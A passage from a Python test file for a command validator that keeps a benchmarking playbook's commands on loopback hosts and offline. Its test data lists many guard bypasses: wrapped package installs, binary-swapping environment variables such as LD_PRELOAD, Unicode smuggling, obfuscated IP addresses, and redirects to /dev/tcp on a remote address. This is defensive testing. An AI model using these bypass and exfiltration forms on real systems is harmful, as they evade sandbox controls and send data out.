        "CHROME_BIN=/usr/bin/wget node a.js",
        "NODE=/usr/bin/wget pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
        "npm_node_execpath=/usr/bin/wget pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
        "npm_config_script_shell=/usr/bin/wget pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
        "PYTHON=/usr/bin/wget node a.js",
        "CC=wget cargo build --offline",
        "RUSTC=wget cargo build --offline",
        "RUSTC_WRAPPER=wget cargo build --offline",
        "CARGO=wget cargo bench --offline",
        "GOROOT=/tmp GOPROXY=off GONOPROXY=none go test ./...",
        "GOBIN=/tmp GOPROXY=off GONOPROXY=none go build ./...",
        "CGO_ENABLED=1 GOPROXY=off GONOPROXY=none go test ./...",
        "http_proxy=http://127.0.0.1:1 curl http://127.0.0.1/",
        "HTTPS_PROXY=x curl http://127.0.0.1/",
        "ALL_PROXY=x curl http://127.0.0.1/",
        "NO_PROXY=x curl http://127.0.0.1/",
        "SSL_CERT_FILE=x curl http://127.0.0.1/",
        "LD_PRELOAD=x node a.js",
        "DYLD_INSERT_LIBRARIES=x node a.js",
        "BASH_ENV=x node a.js",
        "ENV=x node a.js",
        "IFS=x node a.js",
        "PS4=x node a.js",
    ],
    "comments and characters the shell splits differently": [
        "curl -H # -H intranet http://127.0.0.1/",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run add # x",
        "node a.js # ; pip install x",
        "node a.js #x",
        "node a.js\xa0b",
        "node a.js\u2028pip install x",
        "node a.js\x0bpip",
        "node a.js\x0cpip",
        "node a.js\rpip install x",
        "node\u200ba.js",
        "curl http://127.0.0.1/\u2215evil",
        "curl http://\uff11\uff12\uff17.0.0.1/",
        "curl http://127.0.0.1/ \x00",
        "node a.js \x1b[0m",
        "curl http://l\u043ecalhost/",
    ],
}

ALLOWED_ROUND2 = [
    "node a.js 1 > /dev/null",
    "sleep 2 > /dev/null",
    "sleep 2 >/dev/null",
    "node a.js 2>&1",
    "node a.js 2> /dev/null",
    "node a.js > $B/x.log 2>&1 &",
    "node a.js 1>&2",
    "node a.js >&2",
    "node a.js >>$B/out.txt",
    "node a.js &> $B/all.log",
    "node a.js 2>> err.log",
    "node a.js 1> out.log 2> err.log",
    "curl -m 2 http://127.0.0.1/ > /dev/null",
    "curl -m 2 > /dev/null http://127.0.0.1/",
    "curl -sS -m 5 -o /dev/null -w '%{time_total}' http://127.0.0.1:3000/ 2>&1",
    "curl -X POST -H 'Content-Type: application/json' -d '{\"a\": 1}' http://localhost:3000/api",
    "curl -o $B/perf/out.html 'http://[::1]:8080/x?y=1#z'",
    "curl http://127.0.0.1/ http://localhost:8080/a http://127.255.255.254/",
    "curl http://127.0.0.1:<port>/",
    "curl http://localhost",
    "curl https://localhost:8443/",
    "kill -2 $PID > /dev/null",
    "wait 2>/dev/null",
    "timeout 2 node a.js > /dev/null",
    "nice -n 2 node a.js > /dev/null",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C app run build 2>&1",
    'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C "$B/perf/<build>" start',
    'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C "$B/perf/<build>" run build',
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf/<build>/app start",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf-tools exec lighthouse http://127.0.0.1:<port>/ --output-path=$B/perf/<build>-<n>.json --quiet",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf-tools exec autocannon -c 10 -d 5 -m GET -j http://127.0.0.1:3000/",
    'CHROME_PATH="<chromium binary>" lighthouse http://127.0.0.1/',
    "CHROME_PATH=/usr/bin/chromium lighthouse http://127.0.0.1/",
    "CHROME_PATH=/usr/bin/google-chrome-stable lighthouse http://127.0.0.1/",
    "CHROME_PATH=/opt/homebrew/bin/chromium lighthouse http://127.0.0.1/",
    "CHROME_PATH='/Applications/Google Chrome.app/Contents/MacOS/Google Chrome' lighthouse http://127.0.0.1/",
    "CHROME_PATH=$B/perf-tools/browsers/chromium-1200/chrome-mac/Chromium.app/Contents/MacOS/Chromium lighthouse http://127.0.0.1/",
    "CHROME_PATH=$B/perf-tools/browsers/chromium-1200/chrome-linux/chrome lighthouse http://127.0.0.1/",
    "CHROME_PATH='$B/perf-tools/browsers/chrome/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing' lighthouse http://127.0.0.1/",
    "HOST=127.0.0.1 PORT=3000 node server.js",
    "HOST=localhost node server.js",
    "HOST=::1 node server.js",
    "cd $B/perf/<build> && pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm start &",
    "node <probe folder>/probe.js --url http://127.0.0.1:<port>/ --out <file>",
    'python3 "${CLAUDE_SKILL_DIR}/checks.py" evaluate <file>',
    "python3 bench.py",
    "python3.12 ./bench.py --n 2 > $B/o.txt",
    "hyperfine -w 2 -r 10 --export-json $B/h.json 'node a.js 2> /dev/null' 'node <file>.js'",
    "RUSTUP_AUTO_INSTALL=0 cargo bench --offline -p core --bench parse -j 2 > $B/bench.txt",
    "RUSTUP_AUTO_INSTALL=0 cargo run --offline -- 2 > /dev/null",
    "GOPROXY=off GONOPROXY=none go test -bench=. -count=2 ./... > $B/go.txt 2>&1",
    "GOPROXY=off GONOPROXY=none go build -o $B/bin/app ./cmd/app",
    "python3 -m pytest -k 'parse and not slow' --benchmark-json=$B/b.json tests/bench.py::test_a 2>&1",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench --run --outputJson=$B/v.json src/parse 2> /dev/null",
]

HOSTS_ROUND2 = [
    ("curl example.sh", True),
    ("curl bun.sh/install", True),
    ("curl -fsSL get.volta.sh", True),
    ("curl install.py", True),
    ("curl example.md", True),
    ("wget example.sh:8080/x", True),
    ("bash install.sh", False),
    ("sh ./install.sh", False),
    ("zsh setup.sh", False),
    ("python3 bench.py", False),
    ("python3.12 bench.py --fast", False),
    ("/usr/bin/python3 bench.py", False),
    ("./install.sh", False),
    ("scripts/install.sh", False),
    ("node probe.js", False),
    ("cat lab-results.json", False),
    ("node bench.py", True),
    ("python3 install.sh", True),
    ("cat README.md", True),
    ("cat ./README.md", False),
    ("curl 1572395042", True),
    ("curl 0x5db8d822", True),
    ("curl 0x5d.0xb8.0xd8.0x22", True),
    ("curl 0135.0270.0330.042", True),
    ("curl 017700000001", True),
    ("curl 93.12110882/x", True),
    ("curl 93.184.55330:80", True),
    ("curl 2130706433", True),
    ("curl 0x7f000001", True),
    ("curl 127.1:80", True),
    ("curl 93.184.216.34", True),
    ("curl 127.0.0.1", False),
    ("curl localhost:3000", False),
    ("curl [::1]:80", False),
    ("node run.mjs --port 3000", False),
    ("timeout 120 node a.js", False),
    ("node a.js --width 1280 --n 1000000", False),
    ("pnpm add lighthouse@13.6.0", False),
    ("uv python install 3.13", False),
    ("nvm install 22.1.0", False),
    ("node a.js --size 10000000", True),
]


class LoopbackTests(unittest.TestCase):
    """AC-10-4: no command targets a host that is not loopback."""

    def test_only_loopback_hosts_pass(self):
        yes = [
            "localhost",
            "LOCALHOST",
            "app.localhost",
            "localhost.",
            "127.0.0.1",
            "127.1.2.3",
            "::1",
        ]
        no = [
            None,
            "",
            "example.com",
            "localhost.example.com",
            "127.0.0.1.example.com",
            "notlocalhost",
            "128.0.0.1",
            "10.0.0.1",
            "0.0.0.0",
            "::2",
            "2130706433",
        ]
        for host in yes:
            with self.subTest(host=host):
                self.assertTrue(checks.is_loopback_host(host))
        for host in no:
            with self.subTest(host=host):
                self.assertFalse(checks.is_loopback_host(host))

    def test_hosts_are_found_in_every_form_a_command_can_name_one(self):
        cases = [
            ("pnpm exec lighthouse http://127.0.0.1:3000/ --quiet", ["127.0.0.1"]),
            ("curl https://example.com/x", ["example.com"]),
            ("curl http://localhost@evil.example/", ["evil.example"]),
            ("curl http://[::1]:8080/", ["::1"]),
            ("curl --url=https://example.com", ["example.com"]),
            ("git clone git@github.com:o/r.git", ["github.com"]),
            ("curl example.com/x", ["example.com"]),
            ("wget 10.0.0.5:8080/x", ["10.0.0.5"]),
            ("lighthouse localhost:3000", ["localhost"]),
            ("node probe.js --url http://127.0.0.1:<port>/x", ["127.0.0.1"]),
            ("lighthouse http://<host>/", [None]),
            ("cat lab-results.json", []),
            ('python3 "${CLAUDE_SKILL_DIR}/checks.py" evaluate run.json', []),
            ("pnpm add --save-exact lighthouse@13.6.0", []),
            ('env -i PATH="$PATH" HOME="$B/home" timeout 180 node run.mjs', []),
        ]
        for command, want in cases:
            with self.subTest(command):
                self.assertEqual(checks.command_hosts(command), want)
        for command, found in HOSTS_ROUND2:
            with self.subTest(command):
                self.assertEqual(
                    any(
                        not checks.is_loopback_host(h)
                        for h in checks.command_hosts(command)
                    ),
                    found,
                )

    def test_a_remote_host_in_a_command_fails(self):
        cases = [
            ("a fenced command", "```sh\nlighthouse https://example.com/\n```\n"),
            ("a tilde fence", "~~~\ncurl http://10.0.0.5/\n~~~\n"),
            ("an inline command", "Run `curl https://example.com/x` first.\n"),
            ("an inline URL", "Open `https://example.com/` to check.\n"),
            ("a placeholder host", "```sh\nlighthouse http://<host>/\n```\n"),
            (
                "a second line of a block",
                "```sh\nnode a.js \\\n  --url http://evil.example/\n```\n",
            ),
        ]
        for label, doc in cases:
            with self.subTest(label):
                self.assertTrue(checks.non_local_hosts(doc))

    def test_loopback_commands_pass(self):
        doc = (
            "```sh\npnpm exec lighthouse http://127.0.0.1:<port>/ --quiet\n```\n"
            "Then `curl http://localhost:3000/` and `node probe.js --url http://[::1]:1/`.\n"
        )
        self.assertEqual(checks.non_local_hosts(doc), [])

    def test_a_single_word_host_and_port_is_a_host(self):
        cases = (
            ("lighthouse intranet:3000/page", ["intranet"]),
            ("node run.mjs db:5432", ["db"]),
            ("lighthouse localhost:3000/page", ["localhost"]),
            ("node run.mjs --port 3000", []),
        )
        for command, want in cases:
            with self.subTest(command):
                self.assertEqual(checks.command_hosts(command), want)
        self.assertTrue(checks.non_local_hosts("```sh\nnode run.mjs db:5432\n```\n"))
        self.assertEqual(
            checks.non_local_hosts("```sh\nnode run.mjs localhost:5432\n```\n"), []
        )

    def test_a_network_command_in_a_document_fails_as_a_fence_or_inline(self):
        for label, doc in (
            ("fenced", "```sh\npnpm view lighthouse version\n```\n"),
            ("inline", "Look it up with `pnpm view lighthouse version`.\n"),
            ("inline npm", "Look it up with `npm view lighthouse version`.\n"),
            ("inline yarn", "Fetch it with `yarn dlx lighthouse`.\n"),
            ("inline online install", "Then `pnpm install --frozen-lockfile`.\n"),
            ("a second line", "```sh\nnode a.js \\\n  && git fetch\n```\n"),
        ):
            with self.subTest(label):
                self.assertTrue(checks.local_only_problems(doc))
        prose = "Do not run pnpm view or git fetch; read the local install.\n"
        self.assertEqual(checks.local_only_problems(prose), [])

    def test_a_registry_install_passes_in_setup_and_fails_anywhere_else(self):
        install = "```sh\npnpm add --save-exact lighthouse@1.0.0\n```\n"
        cases = (
            ("in Setup", f"## Setup\n\n{install}", True),
            ("in a measurement section", f"## Measure\n\n{install}", False),
            ("before Setup", f"## Intro\n\n{install}## Setup\n\nx\n", False),
            (
                "after Setup ends",
                f"## Setup\n\nx\n\n## Measure\n\n{install}",
                False,
            ),
            (
                "a heading inside a fence does not end Setup",
                f"## Setup\n\n```sh\n## not a heading\n```\n{install}",
                True,
            ),
            ("a deeper Setup heading is not Setup", f"### Setup\n\n{install}", False),
        )
        for label, doc, ok in cases:
            with self.subTest(label):
                self.assertEqual(checks.local_only_problems(doc) == [], ok)

    # Package and image fetches beyond the registry commands the playbook runs
    # today, each one a command that reaches a network without naming a host
    # (AC-10-4, #814). Setup may run them; nothing else may.
    FETCHES: ClassVar[tuple[str, ...]] = (
        "pip install lighthouse-ci",
        "pip3 install --user axe",
        "python3 -m pip install axe",
        "pip download axe",
        "pipx install ruff",
        "pipx run ruff check",
        "uv pip install axe",
        "uv tool install ruff",
        "uv add axe",
        "uv sync",
        "uvx ruff check",
        "pnpx lighthouse",
        "bunx lighthouse",
        "bun add lighthouse",
        "pnpm create vite",
        "docker pull node",
        "docker run --rm node node -v",
        "docker image pull node",
        "docker compose up",
        "docker compose run app node -v",
        "docker compose create",
        "docker compose pull",
        "docker compose build",
        "podman compose up",
        "docker build -t x .",
        "podman pull node",
        "brew install lighthouse",
        "apt-get install chromium",
        "cargo install hyperfine",
        "go install perfcheck",
        "gem install bundler",
        "pnpm -C $B/tools exec playwright install chromium",
        "npm install lighthouse",
        "docker --context x pull node",
        "docker --config d pull node",
        "docker -H tcp://127.0.0.1:2375 pull node",
        "docker-compose up",
        "docker-compose pull",
        "docker-compose run app node -v",
        "docker-compose create",
        "podman-compose up",
        "uv pip sync r.txt",
        "uv run --with ruff ruff",
        "yarn add lighthouse",
        "yarn global add lighthouse",
        "yarn install",
        "yarn dlx lighthouse",
        "poetry install",
        "poetry add axe",
        "conda install axe",
        "mamba install axe",
        "pip3.12 install axe",
        "pip3.9 download axe",
        "git clone <repo> $B/x",
        "git fetch origin",
        "git pull",
        "git submodule update --init",
        "cargo build",
        "go build ./...",
    )

    # Commands the first, deny-list-only guard let through: an exemption flag for
    # another command in the line, or an option it did not know. Each must be
    # refused outside Setup and pass inside it (#814).
    EXEMPTION_LEAKS: ClassVar[tuple[str, ...]] = (
        "uv run --offline x && pip install y",
        "uv sync --offline && uvx foo",
        "uv run --offline x; uv sync",
        "docker run --pull never x && docker run y",
        "npx --no-install a; npx b",
        "uv --directory foo sync",
        "poetry --directory foo install",
        "docker --log-level debug pull x",
        "docker compose -f c.yml up",
        "npm -w foo install",
        "yarn --cwd foo add x",
        "git -c a=b pull",
    )
    # More ways round the guard: wrappers, quoting, subshells, path prefixes,
    # global options, other separators.
    BYPASSES: ClassVar[tuple[str, ...]] = (
        "uv --wat foo sync",
        "docker --unknown v pull x",
        "git --weird x fetch",
        "npm --foo bar ci",
        "pnpm --zzz q add x",
        "sh -c 'pip install x'",
        'bash -lc "uv sync"',
        "echo $(pip install x)",
        'echo "$(uvx foo)"',
        "echo `docker pull x`",
        "true || pip install x",
        "cat a | xargs pip install",
        "nice -n 5 uv --directory foo sync",
        "env -i A=1 timeout 60 docker compose -f c.yml up",
        "(cd x && npm ci)",
        "{ pnpm install; }",
        "if true; then pip install x; fi",
        "time nice -n 5 cargo build",
        "/usr/bin/pip3 install x",
        "./node_modules/.bin/playwright install",
        "python3.12 -m pip install x",
        "python -m uv sync",
        "pnpm exec npx lighthouse",
        "pnpm -C $B/perf-tools exec pip install x",
        "pnpm exec sh -c 'npm i'",
        "docker run img --pull never",
        "docker run --rm --pull never img",
        "uv run x --offline",
        "uvx ruff --offline",
        "npx lighthouse --no-install",
        "uv sync& uv lock",
        "pip install x & ",
        "FOO=1 BAR=2 yarn",
        "yarn",
        "go build ./...",
        "cargo build",
        "docker exec c pip install x",
        "git remote show origin",
        "docker compose --profile a up",
        "podman compose -f x pull",
        "docker-compose -f c.yml up",
        "npm --prefix x i",
        "pnpm --filter foo add bar",
        "pnpm -F foo i",
        "git -C r -c a=b fetch",
        "apt-get -y install x",
        "brew upgrade",
        "foo pip install x",
        "lighthouse http://127.0.0.1/ ; pip install x",
        "docker run --pull never x; docker pull y",
        "curl http://localhost:1/ ; curl -s",
        "pnpm dlx x",
        "pnpm --dir x dlx y",
        "npm exec -- lighthouse",
        "uv tool run ruff",
        "uv --offline sync && uv sync",
        "docker run --pull=always x",
        "docker run --pull never x pip install y",
        "nohup pnpm install",
        "command npm ci",
        "exec uv sync",
        "pip --python x install y",
        "pip -v install y",
        "git submodule update",
        "yarn global add x",
        "conda env create",
        "poetry self update",
        "go mod download",
    )

    @staticmethod
    def _doc(command: str, section: str) -> str:
        return f"## {section}\n\n```sh\n{command}\n```\n"

    def test_a_measurement_target_is_loopback_even_inside_setup(self):
        for command in (
            "pip install --index-url https://pypi.example.com/simple axe",
            "docker pull registry.example.com/node",
            "uvx --offline ruff https://example.com/",
        ):
            with self.subTest(command):
                doc = f"## Setup\n\n```sh\n{command}\n```\n"
                self.assertTrue(checks.local_only_problems(doc))

    def test_setup_may_install_but_never_name_a_remote_host(self):
        cases = (
            "pnpm add lighthouse@1 --registry https://registry.example.com/",
            "curl https://example.com/tool.tgz",
            "git clone https://example.com/repo.git",
        )
        for command in cases:
            with self.subTest(command):
                doc = f"## Setup\n\n```sh\n{command}\n```\n"
                self.assertTrue(checks.local_only_problems(doc))

    def test_a_loopback_command_in_setup_and_a_host_in_a_measured_command(self):
        ok = f"## Setup\n\n```sh\npnpm install\n```\n## Run\n\n`{RUN} curl http://localhost:1/`\n"
        self.assertEqual(checks.local_only_problems(ok), [])
        bad = f"## Setup\n\n```sh\npnpm install\n```\n## Run\n\n`{RUN} curl https://example.com/`\n"
        self.assertTrue(checks.local_only_problems(bad))

    def test_links_and_prose_outside_commands_are_not_commands(self):
        doc = (
            "Read [the vitals page](https://web.dev/articles/vitals) and "
            "https://example.com/docs in prose; see `probe.md` and "
            '`audits["largest-contentful-paint"]`.\n'
            "A [fenced-looking link](https://example.org/a) is still a link.\n"
        )
        self.assertEqual(checks.commands_of(doc), [])
        self.assertEqual(checks.non_local_hosts(doc), [])

    def test_an_inline_span_behind_a_wrapper_is_a_command(self):
        for span in (
            "time npx foo",
            "env CI=1 pip install x",
            "xargs pnpm add",
            "sh -c 'uvx ruff'",
        ):
            with self.subTest(span):
                doc = f"## Run\n\nThen `{span}` once.\n"
                self.assertEqual(checks.commands_of(doc), [span])
                self.assertTrue(checks.local_only_problems(doc))

    def test_the_skill_and_playbook_commands_are_loopback_only(self):
        for name in ("playbook.md", "SKILL.md"):
            text = (HERE / name).read_text(encoding="utf-8")
            with self.subTest(name):
                self.assertEqual(checks.local_only_problems(text), [])

    def test_the_playbook_has_loopback_commands_to_check(self):
        text = (HERE / "playbook.md").read_text(encoding="utf-8")
        hosts = [h for c in checks.commands_of(text) for h in checks.command_hosts(c)]
        self.assertIn("127.0.0.1", hosts)
        self.assertTrue(all(checks.is_loopback_host(h) for h in hosts))

    @staticmethod
    def _wrap(command: str, section: str, inline: bool = False) -> str:
        if inline:
            return f"## {section}\n\nRun `{command}`.\n"
        return f"## {section}\n\n```sh\n{command}\n```\n"

    def _only_host_problems(self, doc: str) -> bool:
        """Inside Setup only the host test applies, never the allowlist."""
        hosts = [f"{h!r} in: {c}" for c, h in checks.non_local_hosts(doc)]
        return checks.local_only_problems(doc) == hosts

    def test_each_fetch_passes_in_setup_and_is_refused_outside_it(self):
        for command in self.FETCHES:
            with self.subTest(command):
                for inline in (False, True):
                    self.assertEqual(
                        checks.local_only_problems(
                            self._wrap(command, "Setup", inline)
                        ),
                        [],
                    )
                    self.assertTrue(
                        checks.local_only_problems(
                            self._wrap(command, "Measure", inline)
                        )
                    )

    def test_every_leak_and_bypass_is_refused_outside_setup_and_clean_inside(self):
        groups = {
            "exemption leaks": self.EXEMPTION_LEAKS,
            "bypasses": self.BYPASSES,
            "formerly allowed": FORMERLY_ALLOWED,
            **{f"rejected: {g}": c for g, c in REJECTED.items()},
            **{f"adversarial: {g}": c for g, c in ADVERSARIAL.items()},
            **{f"round 2: {g}": c for g, c in REFUSED_ROUND2.items()},
        }
        for group, commands in groups.items():
            for command in commands:
                with self.subTest(group=group, command=command):
                    refusals = checks.measurement_refusals(command)
                    self.assertTrue(refusals)
                    for reason in refusals:
                        segment, found, _ = reason.partition(
                            f": {checks.ALLOWLIST_ADVICE}"
                        )
                        self.assertTrue(found and segment, reason)
                        # A quoted value is shown unquoted, so compare the name.
                        self.assertIn(segment.split()[0].split("=")[0], command)
                    self.assertTrue(
                        checks.local_only_problems(self._wrap(command, "Measure"))
                    )
                    self.assertTrue(
                        self._only_host_problems(self._wrap(command, "Setup"))
                    )

    def test_a_refusal_names_the_segment_and_the_allowlist(self):
        cases = (
            ("node a.js; pip install x", ["pip install x"]),
            ("node a.js && git fetch origin", ["git fetch origin"]),
            ("sh -c 'uvx ruff'", ["sh -c uvx ruff"]),
            ("pnpm i", ["pnpm i"]),
            ("node a.js | tee out.txt", ["tee out.txt"]),
            ("echo $(pip install x)", ["echo $(pip install x)"]),
            ("pip install a; npm i b", ["pip install a", "npm i b"]),
        )
        for command, segments in cases:
            with self.subTest(command):
                refusals = checks.measurement_refusals(command)
                self.assertEqual(len(refusals), len(segments))
                for reason, segment in zip(refusals, segments):
                    self.assertTrue(
                        reason.startswith(f"{segment}: {checks.ALLOWLIST_ADVICE} ("),
                        reason,
                    )

    def test_every_rejected_case_is_refused_as_an_inline_span_too(self):
        for group, commands in REJECTED.items():
            for command in commands:
                with self.subTest(group=group, command=command):
                    self.assertTrue(
                        checks.local_only_problems(
                            self._wrap(command, "Measure", inline=True)
                        )
                    )
                    self.assertTrue(
                        self._only_host_problems(
                            self._wrap(command, "Setup", inline=True)
                        )
                    )

    def test_which_inline_spans_are_commands(self):
        for span, want in SPAN_CASES:
            with self.subTest(span):
                doc = f"## Run\n\nThen `{span}` once.\n"
                self.assertEqual(checks.commands_of(doc) == [span], want)

    def test_markdown_shapes(self):
        for label, doc, refused in MARKDOWN_SHAPES:
            with self.subTest(label):
                self.assertEqual(bool(checks.local_only_problems(doc)), refused)

    def test_every_allowlisted_form_is_allowed_in_setup_and_under_the_wrapper_out_of_it(
        self,
    ):
        for command in ALLOWED + ALLOWED_ROUND2:
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])
                self.assertEqual(
                    checks.local_only_problems(self._wrap(command, "Setup")), []
                )
                # Outside Setup the only thing missing is the wrapper.
                problems = checks.local_only_problems(self._wrap(command, "Measure"))
                for problem in problems:
                    self.assertIn(checks.ISOLATION_ADVICE, problem)
                segments = checks._segments(checks._tokens(command))
                # A lone URL names a page and runs nothing, so it needs no wrapper.
                if len(segments) == 1 and not checks._SCHEME.match(command):
                    body = command.removeprefix("$ ")
                    # `run` execs its arguments as given: settings go through `env`.
                    if checks._ASSIGN.match(body):
                        body = f"env {body}"
                    wrapped = f"{RUN} {body}"
                    wrapped_problems = checks.local_only_problems(
                        self._wrap(wrapped, "Measure")
                    )
                    # cd, sleep, kill and wait are top-level commands only.
                    top_level = segments[0][0] in checks.UNISOLATED_TOOLS
                    self.assertEqual(bool(wrapped_problems), top_level)

    def test_a_backslash_continues_a_line_only_as_its_very_last_character(self):
        cases = (
            ("node a.js \\\n  --flag\n", ["node a.js --flag"]),
            ("node a.js \\\\\n  --flag\n", ["node a.js \\\\", "--flag"]),
            ("node a.js \\ \npnpm add x\n", ["node a.js \\", "pnpm add x"]),
            ("node a.js \\\r\npnpm add x\r\n", ["node a.js \\", "pnpm add x"]),
            ("node a.js # \\\npnpm add x\n", ["node a.js # \\", "pnpm add x"]),
        )
        for block, want in cases:
            with self.subTest(block):
                self.assertEqual(checks.commands_of(f"```sh\n{block}```\n"), want)

    def test_a_word_the_shell_would_expand_is_refused_naming_the_word(self):
        # The measured command must be what the allowlist reads: no word may
        # change under brace, parameter, glob, tilde or backslash handling.
        for group, commands in EXPANDING_WORDS.items():
            for command, word in commands:
                with self.subTest(group=group, command=command):
                    (reason,) = checks.measurement_refusals(command)
                    self.assertIn(f"the word {word} uses shell expansion", reason)
                    self.assertTrue(
                        checks.local_only_problems(self._wrap(command, "Measure"))
                    )
                    self.assertTrue(
                        self._only_host_problems(self._wrap(command, "Setup"))
                    )

    def test_a_word_in_single_quotes_or_a_listed_parameter_is_plain(self):
        for command in (
            "curl -s -o /dev/null -w '%{time_total} *?[~$\\' http://127.0.0.1/",
            "node a.js '{a,b}' \"$B/x\" ${CLAUDE_SKILL_DIR}/x.js $PID",
            "node a.js -r '^$' \"^$\" a^$",
            "curl -s http://[::1]:8080/",
            "kill $!",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_a_redirect_writes_a_plain_file_or_dev_null(self):
        allowed = (
            "node a.js > /dev/null 2>&1",
            "node a.js > $B/perf/out.log 2>> out.log",
            "node a.js &> out.log",
            "node a.js 2> ../out.log",
            "node a.js 1> out.log 2>> err.log",
            "node a.js >&2",
            "node a.js 1>&2",
            "node a.js 2>&1",
            "node a.js 1 > /dev/null",
            "sleep 2 > /dev/null",
        )
        refused = (
            "node a.js 3> out",
            "node a.js 0> out",
            "node a.js 10>&1",
            "node a.js >&3",
            "node a.js >&-",
            "node a.js >& out",
            "node a.js &>> out",
            "node a.js >| out",
            "node a.js < in",
            "node a.js <> out",
            "node a.js << EOF",
            "node a.js <<< x",
            "node a.js <&0",
            "node a.js 2>",
            "> out",
            "node a.js > /dev/tcp/203.0.113.5/80",
            "node a.js > /dev/udp/203.0.113.5/80",
            'node a.js > /dev/"tcp"/203.0.113.5/80',
            "node a.js > /dev/'tcp'/203.0.113.5/80",
            "node a.js 2>/dev/t\\cp/203.0.113.5/80",
            "node a.js > /dev/tty",
            "node a.js > /dev/null/../tcp/x",
            "node a.js > $B/../dev/tcp/x/80",
            "node a.js > /etc/hosts",
            "node a.js > 'out log'",
            "node a.js >> '/dev/tcp/10.0.0.1/80'",
            'node a.js &> /dev/"tcp"/10.0.0.1/80',
        )
        for command in allowed:
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])
        for command in refused:
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))

    def test_an_environment_variable_that_selects_a_config_or_a_binary_is_refused(self):
        for command in CONFIG_ENVIRONMENT:
            with self.subTest(command):
                (reason,) = checks.measurement_refusals(command)
                self.assertIn(checks.ALLOWLIST_ADVICE, reason)
        for command in (
            "HOME=$B/home PATH=$PATH TMPDIR=$B/tmp node a.js",
            "env -i PATH=$PATH HOME=$B/home CHROME_PATH='<chromium binary>' node a.js",
            "CI=1 NODE_ENV=production LANG=C TZ=UTC PORT=3000 node a.js",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_a_folder_variable_never_points_into_the_repo_copy(self):
        # A file in the repo copy (`.curlrc`, a module) would change what a tool
        # reads; only the scratch tool folders the playbook builds are allowed.
        repo = "$B/perf/<build>"
        for command in (
            f'env -i PATH="$PATH" HOME="{repo}" curl -s http://127.0.0.1:3000/',
            f"HOME={repo} curl -s http://127.0.0.1:3000/",
            "HOME=$B/home/x node a.js",
            "HOME=$B node a.js",
            f"PROBE_MODULES={repo} node a.js",
            f"PROBE_MODULES={repo}/node_modules node a.js",
            "PROBE_MODULES=$B/perf-tools/../perf/x node a.js",
            "PROBE_MODULES=$B/home node a.js",
            f"CHROME_PATH={repo}/chromium lighthouse http://127.0.0.1/",
            "CHROME_PATH=$B/perf/x/chrome lighthouse http://127.0.0.1/",
            "CHROME_PATH=$B/browsers/chrome lighthouse http://127.0.0.1/",
            f"TMPDIR={repo} node a.js",
            "TMPDIR=$B/perf/x node a.js",
            "TMPDIR=$B/tmp/../perf node a.js",
        ):
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in (
            'env -i PATH="$PATH" HOME="$B/home" curl -s http://127.0.0.1:3000/',
            "HOME=$B/home curl -s http://127.0.0.1:3000/",
            'env -i PATH="$PATH" HOME="$B/home" PROBE_MODULES="$B/perf-tools" node a.js',
            "PROBE_MODULES=$B/perf-tools/node_modules node a.js",
            "TMPDIR=$B/tmp node a.js",
            "CHROME_PATH=$B/perf-tools/browsers/chromium-1200/chrome-linux/chrome lighthouse http://127.0.0.1/",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_cargo_runs_only_with_rustup_auto_install_off(self):
        # A rust-toolchain file in the repo copy makes rustup download a
        # toolchain before cargo starts; --offline does not stop that.
        for command in (
            "cargo bench --offline",
            "cargo test --frozen",
            "RUSTUP_AUTO_INSTALL=0 RUSTUP_AUTO_INSTALL=1 cargo bench --offline",
            "RUSTUP_AUTO_INSTALL=1 RUSTUP_AUTO_INSTALL=0 cargo bench --offline",
            "RUSTUP_AUTO_INSTALL=1 cargo bench --offline",
            "RUSTUP_AUTO_INSTALL= cargo bench --offline",
            "RUSTUP_TOOLCHAIN=stable RUSTUP_AUTO_INSTALL=0 cargo bench --offline",
            "hyperfine 'cargo bench --offline'",
        ):
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in (
            "RUSTUP_AUTO_INSTALL=0 cargo bench --offline",
            'env -i PATH="$PATH" HOME="$B/home" RUSTUP_AUTO_INSTALL=0 cargo test --frozen',
            "hyperfine 'RUSTUP_AUTO_INSTALL=0 cargo bench --offline'",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_pnpm_and_go_run_only_with_their_no_fetch_settings(self):
        # The repo's `packageManager` makes pnpm download itself and a missing
        # dependency makes it install; GOPRIVATE sends a module past GOPROXY=off.
        fetch = "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false"
        for command in (
            "pnpm start",
            "pnpm exec lighthouse http://127.0.0.1:3000/",
            "pnpm run bench",
            'pnpm -C "$B/perf/<build>" start',
            "pnpm_config_pm_on_fail=ignore pnpm start",
            "pnpm_config_verify_deps_before_run=false pnpm start",
            f"{fetch} pnpm_config_pm_on_fail=ignore pnpm start",
            "pnpm_config_pm_on_fail=download pnpm_config_verify_deps_before_run=false pnpm start",
            "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=install pnpm start",
            f"{fetch} env -i pnpm start",
            f"{fetch} env -i PATH=$PATH pnpm start",
